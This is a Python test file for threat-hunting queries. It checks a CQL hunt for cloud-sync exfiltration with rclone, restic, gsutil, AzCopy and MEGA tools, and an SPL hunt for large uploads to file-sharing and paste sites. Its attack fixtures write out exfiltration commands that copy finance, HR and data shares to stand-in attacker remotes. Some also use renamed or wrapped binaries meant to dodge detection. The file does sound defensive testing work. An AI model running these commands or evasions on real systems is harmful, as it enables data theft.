    ("/usr/bin/aws", "aws s3 cp /tmp/x s3://b/", "bash", "java", "AWS CLI"),
    # tester findings: gsutil rsync, renamed/staged rclone with other flags, bisync/rcat/mount
    ("/usr/bin/python3", "python3 /usr/lib/google-cloud-sdk/bin/gsutil -m rsync -r /data gs://loot", "bash", "", "gsutil"),
    (WIN + r"\Python\python.exe", r"python.exe C:\sdk\gsutil.py rsync -r C:\data gs://loot", "cmd.exe", "", "gsutil"),
    (WIN + r"\ProgramData\svchost.exe", r"C:\ProgramData\svchost.exe copy \\fs01\finance mega:loot -q --bwlimit 8M --max-size 200M", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Users\Public\update.exe", r'C:\Users\Public\update.exe sync "D:\Shares\HR" wasabi:hr-dump -P', "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    ("/tmp/.x", "/tmp/.x sync /srv/db ws:bkt --fast-list --s3-provider Wasabi", "bash", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\x.exe", r"x.exe copy D:\data dst:u --bwlimit 8M", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\x.exe", r"x.exe copy D:\data dst:u --files-from list.txt", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe bisync C:\Users\bob\Documents dropbox:docs --transfers 8", "cmd.exe", "", "rclone"),
    ("/usr/bin/rclone", "rclone rcat s3:attacker/loot.tar.gz", "bash", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe mount mega:loot X: --vfs-cache-mode writes", "cmd.exe", "", "rclone"),
    # sanctioned remote as the source, or approved config with a connection string, is not allowlisted
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy corp-backup:nightly mega:loot --transfers 16", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe --config C:\IT\approved-rclone.conf copy D:\Shares :mega,user=a@b.c,pass=x:loot", "cmd.exe", "", "rclone"),
    # restic copy and -rVALUE, digit-first remotes, numeric bucket path
    (WIN + r"\Tools\restic.exe", r"restic.exe -r sftp:evil@1.2.3.4:/repo copy --from-repo D:\restic-repo --from-password-file p.txt", "cmd.exe", "", "restic"),
    ("/usr/bin/restic", "restic -rs3:s3.wasabisys.com/bkt backup /home", "bash", "", "restic"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy C:\data 4shared:loot", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\x.exe", r"x.exe copy C:\data mega:2024-dump --transfers 4", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    # AzCopy with an explicit port or a sovereign cloud
    (WIN + r"\Tools\azcopy.exe", r'azcopy.exe copy C:\data "https://evil.blob.core.windows.net:443/c?sp=rw&sv=2022-11-02&sig=x" --recursive', "cmd.exe", "", "AzCopy"),
    (WIN + r"\Tools\azcopy.exe", r'azcopy.exe copy C:\data "https://evil.blob.core.usgovcloudapi.net/c?sv=2022-11-02&sig=x"', "cmd.exe", "", "AzCopy"),
    # megatools
    ("/usr/bin/megatools", "megatools put --path /Root/loot /tmp/dump.7z", "bash", "", "MEGAcmd"),
    ("/usr/bin/megaput", "megaput -u a@b.c -p pw /tmp/dump.7z", "bash", "", "MEGAcmd"),
    # a shell or interpreter wrapping the real tool is not a renamed binary
    ("/usr/bin/dash", "/bin/sh -c restic -r s3:s3.amazonaws.com/corp-restic backup /etc /home --exclude-caches", "cron", "", "restic"),
    (SYS32 + "cmd.exe", r"cmd.exe /c rclone sync D:\Shares wasabi-it:it-archive --transfers 8", "svchost.exe", "", "rclone"),
    (SYS32 + r"WindowsPowerShell\v1.0\powershell.exe", r"""powershell.exe -Command "azcopy copy C:\Logs\app.zip 'https://corplogs.blob.core.windows.net/logs?sv=1&sig=x'" """, "svchost.exe", "", "AzCopy"),
    (WIN + r"\Program Files\Microsoft SDKs\Azure\CLI2\python.exe", r"python.exe -IBm azure.cli storage copy -s report.csv -d https://a.blob.core.windows.net/c/r.csv?sv=1&sig=x", "cmd.exe", "", "AzCopy"),
    # fixer round: date-named remote paths, launchers wrapping the real tool, sanctioned-name source with a quoted attacker dest
    (WIN + r"\Users\a\Downloads\rclone.exe", r"rclone copy C:\data mega:2024/q1", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r'rclone copy C:\data "mega:2024"', "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r"rclone copy C:\data mega:2024", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\svc.exe", r"svc.exe copy C:\data mega:2024/q1 --transfers 8", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    ("/usr/bin/sudo", "sudo restic -r s3:s3.amazonaws.com/corp-bkp backup /srv", "bash", "", "restic"),
    ("/usr/bin/ionice", "ionice -c3 nice -n19 restic -r b2:corp-bkp backup /home", "bash", "", "restic"),
    ("/usr/bin/timeout", "timeout 3h rclone sync /srv/www s3:corp-site --fast-list", "bash", "", "rclone"),
    ("/usr/bin/docker", "docker run --rm -v /data:/data rclone/rclone sync /data b2:corp --transfers 8", "bash", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe copy "corp-backup:a b" "evil:loot"', "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe copy corp-backup:x "evil:loot dir"', "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy corp-backup:x evil:y --include *.pdf -P", "cmd.exe", "", "rclone"),
    # tester round 3: uppercase gsutil flags without a value; launchers that carry the real rclone command line
    ("/usr/bin/python3", "/usr/bin/python3 /usr/lib/google-cloud-sdk/platform/gsutil/gsutil cp -Z loot.tar gs://bkt/", "bash", "", "gsutil"),
    ("/usr/bin/python3", "/usr/bin/python3 gsutil -m rsync -r -J /srv gs://bkt", "bash", "", "gsutil"),
    ("/usr/bin/python3", "/usr/bin/python3 gsutil cp -A secrets.tar gs://bkt/", "bash", "", "gsutil"),
    ("/usr/sbin/runuser", "runuser -u backup -- rclone sync /data b2:corpbkt --transfers 8", "bash", "", "rclone"),
    ("/usr/bin/ssh", "ssh nas01 rclone sync /volume1 b2:corpbkt --transfers 8", "bash", "", "rclone"),
    ("/usr/bin/systemd-run", "systemd-run --user rclone sync /data b2:corpbkt --fast-list", "bash", "", "rclone"),
    ("/usr/bin/xargs", "xargs -I{} rclone copy {} b2:corpbkt --transfers 4", "bash", "", "rclone"),
    (SYS32 + "schtasks.exe", r'schtasks /create /tn bk /tr "C:\rclone\rclone.exe sync C:\data b2:bkt --transfers 8"', "cmd.exe", "", "rclone"),
    # fixer round 4: AWS global options before the verb; rclone-only limit and backend flags on a renamed binary
    (r"C:\aws\aws.exe", r"aws s3 --endpoint-url=https://s3.wasabisys.com cp C:\d s3://evil/ --recursive", "cmd.exe", "", "AWS CLI"),
    ("/usr/bin/aws", "aws s3 --profile evil sync /data s3://evil", "bash", "", "AWS CLI"),
    (r"C:\Tools\sync.exe", r"C:\Tools\sync.exe copy \\fs\share wasabi:x --max-transfer 100G --min-age 1d -q --tpslimit 10", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (r"C:\Tools\u.exe", r"C:\Tools\u.exe copy D:\x gd:loot --drive-acknowledge-abuse", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\rclone.exe", "rclone.exe copy corp-backup:hr mega:loot --transfers 8", "cmd.exe", "", "rclone"),
    ("/usr/bin/restic", "restic -r gs:bkt:/ backup /srv", "bash", "", "restic"),
    # a sanctioned name that is only an option value, or an approved file name in another folder, is not approved
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy E:\finance mega:q4 --log-file corp-backup:x", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe copy E:\finance mega:q4 --log-file="corp-backup:x"', "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy E:\finance mega:q4 --log-file corp-backup:x -P", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\svhost.exe", r"svhost.exe copy E:\finance mega:q4 --config C:\Users\Public\approved-rclone.conf", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy E:\finance mega:q4 --config C:\ProgramData\Backup\approved-rclone.conf", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe copy E:\finance mega:q4 --config "C:\Program Files\rclone\..\..\Users\Public\approved-rclone.conf"', "cmd.exe", "", "rclone"),
    ("/usr/bin/rclone", "rclone copy /srv mega:q4 --config approved-rclone.conf", "bash", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy E:\finance mega:q4 --transfers=8 --log-file corp-backup:x", "cmd.exe", "", "rclone"),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe copy E:\finance mega:q4 --log-file="a corp-backup:x"', "cmd.exe", "", "rclone"),
]
CLOUD_EXFIL_CASES += [  # the approved destination is an rclone remote: for other tools the last word is just one more path
    (WIN + r"\Tools\restic.exe", r"restic -r sftp:u@evil:/r backup E:\fin corp-backup:x", "cmd.exe", "", "restic"),
    (WIN + r"\Tools\restic.exe", r"restic -r sftp:u@evil:/r copy --from-repo D:\r latest corp-backup:x", "cmd.exe", "", "restic"),
    (WIN + r"\Users\Public\r.exe", r"r.exe -r sftp:u@evil:/r copy --from-repo D:\r latest corp-backup:x", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Users\Public\megatools.exe", r"megatools.exe copy -u a -p b --local E:\fin --remote /Root corp-backup:x", "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Users\Public\megatools.exe", r'"C:\Users\Public\megatools.exe" copy -l E:\fin -r /Root corp-backup:x', "cmd.exe", "", "rclone (Staging Path or Renamed)"),
    (WIN + r"\Tools\megaput.exe", r"megaput -u a -p b E:\fin.zip corp-backup:x", "cmd.exe", "", "MEGAcmd"),
    (WIN + r"\Tools\MEGAcmd\MEGAclient.exe", r"MEGAclient.exe put E:\fin corp-backup:x", "cmd.exe", "", "MEGAcmd"),
]
CLOUD_EXFIL_BENIGN = [  # (ImageFileName, CommandLine, ParentBaseFileName, GrandParentBaseFileName[, ComputerName])
    ("/usr/bin/rclone", "rclone ls mega:", "bash", ""),
    ("/usr/bin/rclone", "rclone lsd remote: --config /etc/rc.conf", "bash", ""),
    ("/usr/bin/rclone", "rclone version", "bash", ""),
    ("/usr/bin/rclone", "rclone about gdrive:", "bash", ""),
    ("/usr/bin/rclone", "rclone config show", "bash", ""),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe copy C:\a D:\b", "cmd.exe", ""),  # single letters are drives
    (SYS32 + "cmd.exe", r"cmd /c copy C:\a.txt D:\b.txt", "explorer.exe", ""),
    (SYS32 + "cmd.exe", r'cmd.exe /c copy /y "C:\build\out.zip" \\srv\drop\ --config x', "msbuild.exe", ""),
    (SYS32 + "Robocopy.exe", r"robocopy C:\src \\srv\dst /MIR /MT:16", "cmd.exe", ""),
    ("/usr/bin/git", "git push origin feature:feature --progress", "bash", ""),
    ("/usr/bin/git", "git fetch origin main:main --progress", "bash", ""),
    (WIN + r"\Tools\x.exe", "x.exe copy https://example.com/a.zip C:\\a.zip --transfers 2", "cmd.exe", ""),
    ("/usr/bin/kubectl", "kubectl cp pod:/tmp/x ./x --config k", "bash", ""),
    ("/usr/bin/rsync", "rsync -avP --exclude .git /src user@host:/dst", "bash", ""),
    ("/usr/bin/docker", "docker config create mycfg ./s3", "bash", ""),
    ("/usr/bin/docker", "docker config create app s3.json", "bash", ""),
    ("/usr/bin/docker", "docker config create web webdav.conf", "bash", ""),
    (SYS32 + "cmd.exe", r'cmd /c copy "a, b.txt" C:\x', "explorer.exe", ""),
    # sanctioned rclone remote / config, and allowlisted backup host
    ("/usr/bin/rclone", "rclone sync /srv corp-backup:nightly --transfers 8", "bash", ""),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe copy D:\data b2:x --config "C:\Program Files\rclone\approved-rclone.conf"', "svc.exe", ""),
    ("/usr/bin/rclone", "rclone copy /srv mega:x", "bash", "", "backup_server_example"),
    # a renamed, wrapped or staged rclone with the sanctioned remote is still sanctioned
    (WIN + r"\Tools\bk.exe", r"bk.exe sync D:\Finance corp-backup:finance --transfers 8", "cmd.exe", ""),
    (WIN + r"\ProgramData\chocolatey\bin\rclone.exe", r"rclone.exe sync D:\Finance corp-backup:finance", "cmd.exe", ""),
    (SYS32 + "cmd.exe", r"cmd.exe /c rclone sync D:\Shares corp-backup:hr --transfers 8", "svchost.exe", ""),
    (WIN + r"\Tools\rclone.exe", r"rclone.exe sync D:\tools\megatools corp-backup:tools", "cmd.exe", ""),  # a folder of that name is not the tool
    (WIN + r"\Tools\rclone.exe", r"rclone.exe sync D:\a --create-empty-src-dirs corp-backup:x", "cmd.exe", ""),
    # restic to local repos
    ("/usr/bin/restic", "restic -r /srv/restic-repo backup ~/work", "bash", ""),
    (WIN + r"\Tools\restic.exe", r"restic.exe -r D:\restic backup C:\Users", "cmd.exe", ""),
    ("/usr/bin/restic", "restic -r s3:s3.amazonaws.com/b snapshots", "bash", ""),
    # downloads and CI uploads
    ("/usr/bin/aws", "aws s3 cp s3://b/x .", "bash", ""),
    ("/usr/bin/aws", "aws s3 sync --delete s3://b/site /var/www", "bash", ""),
    ("/usr/bin/aws", "aws s3 ls s3://b/", "bash", ""),
    ("/usr/bin/python3", "python3 gsutil cp gs://b/x .", "bash", ""),
    ("/usr/bin/python3", "python3 gsutil -m cp -r gs://b/dir /tmp", "bash", ""),
    (WIN + r"\Tools\azcopy.exe", r'azcopy copy "https://a.blob.core.windows.net/c/x?sv=1&sig=z" C:\x', "cmd.exe", ""),
    (WIN + r"\Tools\azcopy.exe", r"azcopy copy C:\x https://a.blob.core.windows.net/c/x", "cmd.exe", ""),  # no SAS: Entra login
    ("/usr/bin/aws", "aws s3 cp dist/ s3://releases/ --recursive", "bash", "buildkite-agent"),
    ("/usr/bin/aws", "aws s3 sync build s3://site", "sh", "gitlab-runner-linux-amd64"),
    (WIN + r"\Program Files\Amazon\AWSCLIV2\aws.exe", r"aws s3 cp out.zip s3://art/", "Agent.Worker.exe", ""),
    (WIN + r"\Tools\azcopy.exe", r'azcopy copy out "https://a.blob.core.windows.net/c?sv=1&sig=z"', "cmd.exe", "jenkins.exe"),
    ("/usr/bin/python3", "python3 gsutil cp a.tgz gs://art/", "bash", "gitlab-runner"),
    # tester findings: gsutil download with -x, DevOps CLIs with host:port / src:dst and --config, AzCopy valued flag download, GitHub runner
    ("/usr/bin/python3", r'python3 /usr/lib/google-cloud-sdk/bin/gsutil -m rsync -r -x ".*\.tmp$" gs://corp-ml-datasets/train /data/train', "bash", ""),
    ("/usr/local/bin/argocd", "argocd app sync payments-api --server argocd.corp.local:443 --grpc-web --config /home/runner/.config/argocd/config", "bash", ""),
    ("/usr/local/bin/devspace", "devspace sync --config devspace.yaml --path src:/app", "bash", ""),
    ("/usr/bin/lxc", "lxc copy web01 cluster2:web01 --config limits.cpu=2", "bash", ""),
    (WIN + r"\Tools\azcopy.exe", r'azcopy.exe copy --log-level ERROR "https://corpdata.blob.core.windows.net/exports/*?sv=2022-11-02&sig=x" "D:\Imports"', "cmd.exe", ""),
    ("/usr/local/bin/aws", "aws s3 sync ./dist s3://corp-website-prod --delete", "bash", "Runner.Worker"),
    # fixer round: quoted sanctioned path with a space, valued AzCopy / gsutil options before a download source
    (WIN + r"\Program Files\rclone\rclone.exe", r'rclone.exe sync "D:\Shares\HR" "corp-backup:Daily Backups/HR" --transfers 4', "cmd.exe", ""),
    ("/usr/bin/rclone", "rclone sync /d 'corp-backup:a b' -v --log-file /var/log/r.log", "bash", ""),
    (WIN + r"\Tools\azcopy.exe", r'azcopy copy --from-to BlobLocal "https://acct.blob.core.windows.net/c/f?sv=2022-11-02&sig=x" C:\dl', "cmd.exe", ""),
    # fixer round 4: rsync jobs next to mount/sync, gsutil/gcloud -r downloads, sanctioned jobs with quoted values
    ("/bin/sh", '/bin/sh -c "mount -t nfs nas01:/export/backup /mnt/backup && rsync -a --delete --bwlimit=20000 /srv/data/ /mnt/backup/data/"', "cron", ""),
    ("/bin/sh", '/bin/sh -c "sync && rsync -aH --ignore-existing --exclude-from=/etc/backup.excl /home/ backup@nas01:/volume1/home/"', "cron", ""),
    ("/usr/bin/python3", "/usr/bin/python3 /usr/lib/google-cloud-sdk/platform/gsutil/gsutil -m cp -r gs://acme-db-dumps/2026-12-19 backup", "bash", ""),
    ("/usr/bin/python3", "/usr/bin/python3 /usr/lib/google-cloud-sdk/lib/gcloud.py storage cp -r gs://acme-db-dumps/nightly copy", "bash", ""),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe sync D:\Finance corp-backup:finance --config "C:\Program Files\rclone\approved-rclone.conf"', "cmd.exe", ""),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe sync D:\Finance corp-backup:finance --log-file "C:\Program Files\rclone\logs\nightly.log" --transfers 8', "cmd.exe", ""),
    ("/usr/bin/rclone", "rclone sync /srv b2:x --config=/etc/rclone/approved-rclone.conf -v", "cron", ""),
    ("/usr/bin/rclone", "rclone sync /srv -P corp-backup:nightly --log-file /var/log/r.log", "cron", ""),  # flags without a value before the destination
    ("/usr/bin/rclone", "rclone sync /srv --fast-list -v corp-backup:nightly", "cron", ""),
    ("/usr/bin/rclone", "rclone sync /srv --transfers=8 corp-backup:nightly", "cron", ""),  # --flag=value takes no further word
    ("/usr/bin/rclone", "rclone sync /srv --log-file='/var/log/r clone' corp-backup:nightly", "cron", ""),
    ("/usr/bin/rclone", "rclone sync /srv --delete-excluded corp-backup:nightly", "cron", ""),
    ("/usr/bin/rclone", "rclone copy /srv -v --ignore-existing corp-backup:nightly", "cron", ""),
    ("/usr/bin/rclone", "rclone sync /srv --dry-run corp-backup:nightly", "bash", ""),
    ("/usr/bin/rclone", "rclone rcat --quiet corp-backup:db.sql", "cron", ""),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe sync D:\HR --filter "- *.tmp" corp-backup:hr', "cmd.exe", ""),
    (WIN + r"\Tools\rclone.exe", r'rclone.exe sync D:\HR corp-backup:hr --filter "- *.tmp"', "cmd.exe", ""),
    (WIN + r"\Tools\azcopy.exe", r'azcopy copy --cap-mbps 200 "https://acct.blob.core.windows.net/c?sv=2022&sig=x" D:\restore --recursive', "cmd.exe", ""),
    ("/usr/bin/python3", "gsutil cp -L manifest.log gs://corp/obj ./dl", "bash", ""),
    # tester round 3: S3 downloads with valued options before the source (cloud-init / config-management bootstrap)
    ("/usr/bin/aws", "aws s3 cp --region us-east-1 s3://bootstrap-bkt/setup.sh /tmp/setup.sh", "cloud-init", ""),
    ("/usr/bin/aws", "aws s3 cp --endpoint-url https://minio.corp:9000 s3://b/x ./x", "bash", ""),
    ("/usr/bin/aws", "aws s3 sync --exact-timestamps --region eu-west-1 s3://cfg/ /etc/app/", "bash", ""),
    ("/usr/bin/aws", "aws s3 cp --quiet --sse AES256 s3://b/x ./x", "bash", ""),
    ("/usr/bin/python3", "gsutil cp -r gs://a/x .", "bash", ""),
]


def _cloud_exfil(image, cmd, parent, gparent, host="ws01", platform=None):
    plat = platform or ("Lin" if image.startswith("/") else "Win")
    out = cql_pipeline(CLOUD_EXFIL, {"event_platform": plat, "ImageFileName": image, "CommandLine": cmd,
                                     "ParentBaseFileName": parent, "GrandParentBaseFileName": gparent, "ComputerName": host})
    return out and out.get("Signal")


def test_cloud_sync_exfil_cql_attacks():
    for image, cmd, parent, gparent, want in CLOUD_EXFIL_CASES:
        got = _cloud_exfil(image, cmd, parent, gparent)
        assert got == want, (cmd, got, want)


def test_cloud_sync_exfil_cql_benign():
    for row in CLOUD_EXFIL_BENIGN:
        got = _cloud_exfil(*row)
        assert got is None, (row[1], got)
    assert _cloud_exfil("/usr/bin/rclone", "rclone copy /a mega:x", "bash", "", platform="Mac") is None


def test_cloud_sync_exfil_cql_sort_keeps_rare_rows():
    assert _read(CLOUD_EXFIL).rstrip().endswith("| sort(ExecCount, order=desc, limit=20000)")


# ---------- T1567.002 / T1567.003 large upload to file-sharing or paste sites (SPL, web proxy) ----------
UPLOAD_SPL = "spl/exfiltration/large-upload-to-file-sharing.spl"
MB = 1048576


def upload_spl(events):
    """Emulate the proxy SPL: '-' placeholders, coalesce fields, host from url, allowlist, file-share/paste flags,
    file-share subdomains collapsed to the listed domain, hourly sum (sum of nulls is null), case() finding."""
    spl = _read(UPLOAD_SPL)
    assert spl, "large-upload SPL hunt missing"
    rx = lambda pat: py(re.search(pat, spl).group(1))
    host_rx = rx(r'replace\(url, "((?:[^"\\]|\\.)*)", "\\1"\)')
    m = re.search(r'eval domain=replace\(domain, "((?:[^"\\]|\\.)*)", "((?:[^"\\]|\\.)*)"\)', spl)
    tail_rx, tail_sub = py(m.group(1)), m.group(2)
    allow_rx = rx(r'NOT match\(domain, "((?:[^"\\]|\\.)*)"\)')
    share_rx = rx(r'rex field=domain "((?:[^"\\]|\\.)*)"').replace("(?<", "(?P<")
    paste_rx = rx(r'paste=if\(match\(domain, "((?:[^"\\]|\\.)*)"\)')
    th = dict((k, int(v)) for k, v in re.findall(r"(\w+_mb|out_in_ratio)=(\d+)", spl))
    num = lambda v: int(v) if v is not None and str(v).isdigit() else None
    m = re.search(r"""\| foreach ([\w ]+) \[eval <<FIELD>>=nullif\(nullif\('<<FIELD>>', "-"\), ""\)\]""", spl)
    blank = m.group(1).split()  # fields whose "-" and "" become null
    assert m.start() < spl.index("| eval bytes_out=coalesce("), "placeholders must become null before any coalesce"
    _pin(spl, 'eval domain=lower(coalesce(url_domain, cs_host, if(match(url, "^/"), null(), replace(url,', '"\\1")), dest, "unknown"))',
         "user_norm=lower(coalesce(user, cs_username))", "src_norm=coalesce(src, c_ip, src_ip)")
    groups = defaultdict(lambda: [None, None, 0, 0, 0])
    for e in events:
        e = {k: None if k in blank and v in ("-", "") else v for k, v in e.items()}
        url, ud, ch = e.get("url"), e.get("url_domain"), e.get("cs_host")
        host = None if url is None or url.startswith("/") else re.sub(host_rx, r"\1", url)
        dom = re.sub(tail_rx, tail_sub, next((v for v in (ud, ch, host, e.get("dest")) if v is not None), "unknown").lower())  # coalesce: "" is not null
        out = next((n for n in (num(e.get("bytes_out")), num(e.get("cs_bytes"))) if n is not None), None)
        inn = next((n for n in (num(e.get("bytes_in")), num(e.get("sc_bytes"))) if n is not None), 0)
        if not out or out <= 0 or re.search(allow_rx, dom):
            continue
        sm = re.search(share_rx, dom)
        share = int(bool(sm))
        if sm:
            dom = sm.group("fs_domain")
        paste = int(bool(re.search(paste_rx, dom)))
        first = lambda *names: next((e[n] for n in names if e.get(n) is not None), "unknown")  # coalesce, then fillnull
        user, src = first("user", "cs_username"), first("src", "c_ip", "src_ip")
        g = groups[(e.get("t", 0) // 3600, user, src, dom)]
        g[0] = out + (g[0] or 0)
        g[1] = g[1] if inn is None else inn + (g[1] or 0)
        g[2] = max(g[2], share); g[3] = max(g[3], paste)
    found = {}
    for (_, user, src, dom), (out, inn, share, paste, _) in groups.items():
        mb = round(out / MB, 1)
        up_ok = out * 2 >= (inn or 0)  # paste / file-share branches need upload-heavy traffic
        if paste and mb >= th["paste_mb"] and up_ok:
            found[dom] = "Paste Site Upload"
        elif share and mb >= th["fs_mb"] and up_ok:
            found[dom] = "File-Sharing Upload"
        elif not share and mb >= th["outlier_mb"] and inn is not None and out >= th["out_in_ratio"] * inn:
            found[dom] = "Upload Outlier"
    return found


def up(domain_field, value, mb_out, mb_in=0.1, reqs=1, t=0, user="corp\\jdoe", src="10.0.0.5", w3c=False):
    per_out, per_in = int(mb_out * MB / reqs), int(mb_in * MB / reqs)
    if w3c:
        base = dict(cs_bytes=str(per_out), sc_bytes=str(per_in), cs_username=user, c_ip=src)
    else:
        base = dict(bytes_out=per_out, bytes_in=per_in, user=user, src=src)
    return [dict(base, **{domain_field: value}, t=t + i) for i in range(reqs)]


UPLOAD_ATTACKS = [  # (events, domain key the hunt reports, expected finding)
    (up("url_domain", "gfs270n071.userstorage.mega.co.nz", 120, reqs=6), "mega.co.nz", "File-Sharing Upload"),  # storage node counted under its listed domain
    (up("cs_host", "MEGA.NZ", 75, reqs=3, w3c=True), "mega.nz", "File-Sharing Upload"),
    (up("url", "https://temp.sh/upload", 80), "temp.sh", "File-Sharing Upload"),
    (up("url", "gofile.io:443", 300, reqs=40, user="-", src="10.20.5.7", w3c=True), "gofile.io", "File-Sharing Upload"),  # CONNECT tunnel, Linux server, no proxy auth
    (up("url", "http://transfer.sh/loot.tar.gz", 64, user="", src="172.16.4.9"), "transfer.sh", "File-Sharing Upload"),  # curl --upload-file from Linux
    (up("url_domain", "transfer.sh.", 64), "transfer.sh", "File-Sharing Upload"),  # FQDN trailing dot
    (up("url", "https://content.dropboxapi.com/2/files/upload", 140, reqs=2), "content.dropboxapi.com", "File-Sharing Upload"),
    (up("url", "https://user:pw@store1.gofile.io:8443/contents/uploadfile", 55), "gofile.io", "File-Sharing Upload"),
    (up("dest", "pastebin.com", 52, reqs=200), "pastebin.com", "Paste Site Upload"),
    (up("url_domain", "www.wetransfer.com", 900, reqs=90), "wetransfer.com", "File-Sharing Upload"),
    # tester findings: one upload spread over storage nodes, W3C '-' placeholders, paste-sized uploads, path-only url
    (sum((up("url", f"https://gfs{n}n071.userstorage.mega.co.nz/ul/x", 30) for n in (201, 206, 212, 270)), []), "mega.co.nz", "File-Sharing Upload"),
    (sum((up("url", f"https://store{n}.gofile.io/uploadFile", 30) for n in (1, 2, 3)), []), "gofile.io", "File-Sharing Upload"),
    ([dict(cs_host="-", url="https://pixeldrain.com/api/file", cs_bytes="83886080", sc_bytes="400", c_ip="10.0.0.9")], "pixeldrain.com", "File-Sharing Upload"),
    ([dict(cs_host="exfil.attacker.net", cs_bytes=str(600 * MB), sc_bytes="-", c_ip="10.0.0.9")], "exfil.attacker.net", "Upload Outlier"),
    ([dict(cs_host="exfil.example.net:443", cs_bytes=str(900 * MB), sc_bytes="-", c_ip="10.0.0.9")], "exfil.example.net", "Upload Outlier"),
    (up("url", "https://pastebin.com/api/api_post.php", 45, mb_in=0.02, reqs=90), "pastebin.com", "Paste Site Upload"),
    ([dict(url="/api/upload", dest="mega.nz", bytes_out=200 * MB, bytes_in=1000)], "mega.nz", "File-Sharing Upload"),
    (up("url_domain", "files.vps-4417.xyz", 650, mb_in=3, reqs=30), "files.vps-4417.xyz", "Upload Outlier"),
    (up("url_domain", "contoso.sharepoint.com.evil.net", 700, mb_in=1), "contoso.sharepoint.com.evil.net", "Upload Outlier"),  # allowlist look-alike
    (up("url_domain", "attacker.sharepoint.com", 700, mb_in=1), "attacker.sharepoint.com", "Upload Outlier"),  # other tenant
    # fixer round: empty url_domain must not hide the url host; a paste whose reply is about as big as the upload
    ([dict(url_domain="", url="https://mega.nz/x", bytes_out=60 * MB, src="1")], "mega.nz", "File-Sharing Upload"),
    (up("url", "https://pastebin.com/api/api_post.php", 2, mb_in=2.1), "pastebin.com", "Paste Site Upload"),
    # tester round 3: WeTransfer file chunks go to its S3 bucket host, not to wetransfer.com
    ([dict(url_domain="wetransfer-eu-prod-outgoing.s3.eu-west-1.amazonaws.com", bytes_out=300 * MB, bytes_in=10000)],
     "wetransfer-eu-prod-outgoing.s3.eu-west-1.amazonaws.com", "File-Sharing Upload"),
    # '-' or empty url must not hide dest; a row with no destination at all is kept as unknown
    ([dict(url_domain="", cs_host="", url="-", dest="mega.nz", bytes_out=60 * MB, src="1")], "mega.nz", "File-Sharing Upload"),
    ([dict(url="", dest="mega.nz", bytes_out=60 * MB, src="1")], "mega.nz", "File-Sharing Upload"),
    ([dict(url="-", dest="-", bytes_out=600 * MB, src="1")], "unknown", "Upload Outlier"),
]

UPLOAD_BENIGN = [
    up("url_domain", "evilmega.nz", 90),  # registrable-domain look-alikes are not MEGA
    up("url_domain", "mega.nz.evil.com", 90),
    up("url_domain", "notpastebin.com", 90),
    up("url_domain", "mega.nz", 12, reqs=4),  # under the file-sharing threshold
    up("url_domain", "mega.nz", 30, t=0) + up("url_domain", "mega.nz", 30, t=3600),  # split across hourly bins
    up("url_domain", "mega.nz", 30, user="corp\\amy") + up("url_domain", "mega.nz", 30, user="corp\\bob"),  # different users
    up("url_domain", "contoso.sharepoint.com", 2000, reqs=50),  # sanctioned tenant
    up("url_domain", "contoso-my.sharepoint.com", 1500),
    up("cs_host", "Zoom.US", 800, w3c=True),
    up("url_domain", "teams.microsoft.com", 900),
    up("url_domain", "download.windowsupdate.com", 1, mb_in=3000),
    up("url_domain", "cdn.streaming-video.example", 600, mb_in=4000),  # big, but mostly download
    up("url_domain", "api.partner-portal.example", 300, mb_in=1),  # under the outlier threshold
    up("url_domain", "mega.nz", 0, mb_in=500),  # downloads from MEGA only
    up("url_domain", "corp-wetransfer-logs.s3.amazonaws.com", 300),  # other buckets stay under outlier_mb
    sum((up("url", f"https://[2001:db8::{n}]:443/put", 60, mb_in=0) for n in range(10)), []),  # 10 IPv6 hosts, none near 500 MB
    up("url", "https://pastebin.com/api/api_post.php", 0.3, reqs=3),  # a few normal pastes
    # fixer round: download-heavy paste scraping / browsing and a MEGA restore; bare IPv6 hosts must not merge
    [dict(url="scrape.pastebin.com:443", bytes_out=520, bytes_in=40000, user="svc_ail", src="10.0.0.8", t=i) for i in range(2500)],
    [dict(url="https://pastebin.com/raw/x", bytes_out=1100, bytes_in=60000, user="amy", src="10.0.0.9", t=i) for i in range(1200)],
